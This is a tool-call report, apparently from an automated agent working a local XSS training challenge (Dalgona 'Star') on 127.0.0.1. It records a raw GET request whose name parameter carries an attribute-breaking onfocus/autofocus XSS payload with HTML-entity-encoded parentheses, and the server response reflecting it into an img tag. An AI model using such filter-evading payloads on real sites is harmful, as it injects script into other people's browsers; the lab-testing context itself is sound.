# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-3
- **Identifier**: packet_mode_html_entity_encode
- **Call ID**: 3InhCYkG6MT5zJ0jbxKZEafzy4d

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
keyword: onfocus
method: GET
packet: |
    GET /page?name=%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 HTTP/1.1
    Host: 127.0.0.1:32822
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Accept: text/html,application/xhtml+xml
redirect-times: 3
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32822/page?name=%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 (https=false)
[info] request packet (291 bytes):
GET /page?name=%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22 HTTP/1.1
Host: 127.0.0.1:32822
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: text/html,application/xhtml+xml


[info] remote 127.0.0.1:32822 is open
[info] dns: 88ns, connect: 285.152µs, server: 202.491985ms, total: 205.308481ms
[info] response: HTTP/1.0 200 OK (body size: 938)
[info] request packet [size:291] saved to /home/djx/yakit-projects/temp/http-request-3213350911.txt
[info] response packet [size:1114] saved to /home/djx/yakit-projects/temp/http-response-3101323594.txt
[info] response packet (1114 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
X-XSS-Protection: 0
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 03:28:32 GMT
Content-Length: 938


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss20.css">
            <title>Dalgona - Star</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name..." ><img src="" onfocus=alert&#40;'XSS'&#41; autofocus="">
                </form>
            </div>
        </div>
    </html>

[info] searching keyword pattern: onfocus
[info] keyword match:
  21 |                     <img class="text-img" src="static/img/logo5_white.png">
  22 |                     
  23 |                     <div class="solution-text"><img src="static/img/cookies/error_star.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
  24 >                     <input type=text name=name placeholder="Enter your name..." ><img src="" onfocus=alert&#40;'XSS'&#41; autofocus="">
                                                                                                     ^~~~~~~~                                 
  25 |                 </form>
  26 |             </div>
  27 |         </div>

``````````

## STDERR

(empty)
